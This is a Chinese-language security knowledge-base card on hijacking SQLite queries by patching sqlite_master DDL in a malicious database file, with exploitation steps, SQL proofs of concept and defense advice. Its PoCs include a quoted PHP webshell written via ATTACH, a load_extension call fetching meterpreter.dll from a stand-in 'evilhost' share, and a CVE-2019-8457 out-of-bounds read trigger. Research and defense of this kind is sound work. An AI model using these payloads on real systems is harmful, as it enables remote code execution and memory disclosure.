---
id: web-generic-sqli-sqlite-malicious-db-ddl-patch-view-query-hijack
title: SQLite 恶意数据库文件的查询劫持：改 sqlite_master 的 DDL（须 create 开头），用同名 CREATE VIEW 替换目标表，把应用固定的 SELECT 变成攻击者控制的子查询
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-malicious-db-ddl-patch-view-query-hijack
tags:
- sqlite
- sqli
- ddl
- sqlite-master
- view
- query-hijack
- malicious-database
- cve-2019-8457
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T04:02:57+08:00'
  notes: 已对照 content.md 与 39 张截图核对：sqlite_master 结构(图02)、sqlite3InitCallback 的 create 前缀校验与 sqlite3_prepare(图04)、CREATE VIEW 劫持 dummy 的 sqlite_version/printf 演示(图06-09)、ATTACH/load_extension 不可用说明(图11/12)、rtreenode OOB 的 CVE-2019-8457 演示(图14/15)均一致；未本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-malicious-db-ddl-patch-view-query-hijack/
draft: false
kb_aliases:
- SQLite query hijacking
- SQLite 查询劫持
- DDL patch sqlite_master
- CREATE VIEW 替换表
- sqlite_master DDL 补丁
- 恶意 SQLite 数据库
- sqlite3InitCallback create 前缀
---

## 一句话结论

攻击者能控制目标要打开/查询的 SQLite 数据库文件时，可直接改 `sqlite_master.sql` 列的 DDL：SQLite 加载 schema 时只要求语句以 `create ` 开头（`sqlite3InitCallback` 先 `sqlite3_strnicmp(argv[2],"create ",7)==0` 再 `sqlite3_prepare`），于是把目标应用要查的表定义成**同名 `CREATE VIEW ... AS SELECT (攻击者子查询)`**，应用那条硬编码的 `SELECT ... FROM <表>` 就会被劫持为执行攻击者定义的子查询——从“控制数据库内容”升级到“控制 SQLite 解释器上执行的查询”。

## 原理

- **sqlite_master**：每个 SQLite 库都有 `sqlite_master(type TEXT, name TEXT, tbl_name TEXT, rootpage INTEGER, sql TEXT)`；`sql` 列是对象的 DDL 纯文本（hexdump 数据库文件里能直接看到 `CREATE TABLE my_table (col_a TEXT, col_b TEXT)`），可被直接改文件篡改。
- **加载时的校验**：`sqlite3LocateTable()` 读 sqlite_master 模式并回调 `sqlite3InitCallback` 校验每条 DDL——它只检查 `sqlite3_strnicmp(argv[2],"create ",7)==0` 就 `sqlite3_prepare(db, argv[2], -1, &pStmt, 0)`。所以：`ATTACH`/`INSERT` 等语句放不进去，但任何 `CREATE` 对象（VIEW/TRIGGER/TABLE/VIRTUAL TABLE/INDEX）都可以。
- **CREATE VIEW 劫持查询**：VIEW 就是预先打包的 SELECT。把目标原本要读的表（如 `dummy`）改成同名 VIEW，列用攻击者子查询填充：`CREATE VIEW dummy(cola, colb) AS SELECT (<sub-query-1>), (<sub-query-2>);`。目标执行 `SELECT col_a, col_b FROM dummy;` 时，得到的就是子查询的结果（如 `SELECT sqlite_version()`、`SELECT printf(...)`）。
- **扩大攻击面**：原来只有“受限的 header 解析 + 无法控制的固定查询”；劫持查询后攻击者可与 SQLite 解释器大部分交互（任意 SQL 表达式、SQLite 函数），这也是后续 QoP 内存原语的加载入口。
- **为什么不用老套路**：SQLite 注入里 `ATTACH DATABASE '/var/www/lol.php' ... INSERT ... '<? system($_GET['cmd']); ?>'` 写 webshell 的方法在 sqlite_master DDL 里用不了（DDL 必须以 create 开头）；`load_extension()` 默认禁用。
- 原文同节演示：用查询劫持触发其发现的 **CVE-2019-8457**（RTREE 虚拟表首列应为整型，造一个首列是字符串的 rtree 再调 `rtreenode(2,a)` → OOB 读，返回值里有内存内容）。

## 触发条件

- 攻击者可控制目标应用将打开/查询的 SQLite 数据库文件（如密码窃取器 C2 收集的 db、上传的 db、被替换的 iOS 数据库等）。
- 目标应用打开该 DB 并对某些表/列执行固定查询。
- SQLite 不校验数据库文件完整性（无签名）；应用没有校验 schema 与预期一致。

## 利用步骤

1. 找到目标要打开的 SQLite 文件及其会执行的查询与表/列名（如 `SELECT BodyRich FROM Notes`）。
2. 把 sqlite_master 中该表的 DDL（或新增一条 `type='view'` 的记录）改成同名 `CREATE VIEW <表>(<列...>) AS SELECT (<子查询1>),(<子查询2>);`。
3. 保存该数据库文件交回目标（或作为它即将读取的文件）。
4. 目标执行原查询 → 子查询执行。（本地用 sqlite3 shell 打开改后的 DB 执行原 SQL 验证。）
5. 利用 SQLite 表达式的求值能力搭载 QoP 内存原语等（见关联卡）。

## PoC

```sql
-- 原表：CREATE TABLE dummy (col_a TEXT, col_b TEXT);
-- 目标应用查询：SELECT col_a, col_b FROM dummy;

-- 改为同名 VIEW（列名/数量与原表一致）
CREATE VIEW dummy(cola, colb) AS SELECT
    (SELECT sqlite_version()),
    (SELECT printf('SQLite implemented their own %s','printf'));

SELECT cola, colb FROM dummy;
-- 输出：3.24.0|SQLite implemented their own printf
```

```sql
-- 原文对照：普通 SQLi 里的 ATTACH 写 webshell 与 load_extension（在 DDL 补丁里都不行：DDL 必须 create 开头；load_extension 默认禁用）
ATTACH DATABASE '/var/www/lol.php' AS lol;
CREATE TABLE lol.pwn (dataz text);
INSERT INTO lol.pwn (dataz) VALUES ('<? system($_GET['cmd']); ?>');--
SELECT load_extension('\\evilhost\evilshare\meterpreter.dll','DllMain');--
```

```sql
-- 用查询劫持触发 CVE-2019-8457（rtree 首列字符串 + rtreenode）：原文 OOB.db 演示
CREATE VIRTUAL TABLE rtree USING rtree(a, b, c);
INSERT INTO rtree VALUES("some text", 1, 2);
CREATE VIEW dummy(cola, colb) AS SELECT ('1337'), (SELECT rtreenode(2, a) FROM rtree);
SELECT cola, colb FROM dummy;
```

原文在 SQLite 3.24.0 演示；未在本机复现。

## 变体与关联

- QoP 原语：[[web-generic-sqli-sqlite-qop-query-oriented-programming-primitives]]；CVE-2015-7036：[[web-generic-sqli-sqlite-cve-2015-7036-fts3-tokenizer-pointer-leak-overwrite]]；完整链：[[web-generic-sqli-sqlite-qop-full-chain-php-password-stealer-c2]]；iOS 持久化：[[mobile-ios-addressbook-sqlitedb-replace-persistence-fts3-tokenizer]]。
- 变体：CREATE TRIGGER/VIRTUAL TABLE 也可做同名对象；VIEW 的列名数量要对上目标查询使用的列。
- 原有 SQLite 注入写文件卡（ATTACH）可对照：[[web-generic-sqli-sqlite-attach-database-write-template-include]] 等。

## 检测与防御

- 不要打开来路不明的 SQLite 数据库：打开前校验 sqlite_master，确认没有异常 VIEW/触发器/虚拟表，DDL 与预期一致。
- 对不可信来源的 DB 用只读打开并限制可用函数；升级 SQLite（3.20+ 的 bindptr 等缓解）。
- 手机侧数据库应做完整性与签名校验/沙箱隔离（参见 iOS 卡）。
- 审计中 grep `sqlite_master`、`CREATE VIEW`、异常 view 名称可发现此类后门。
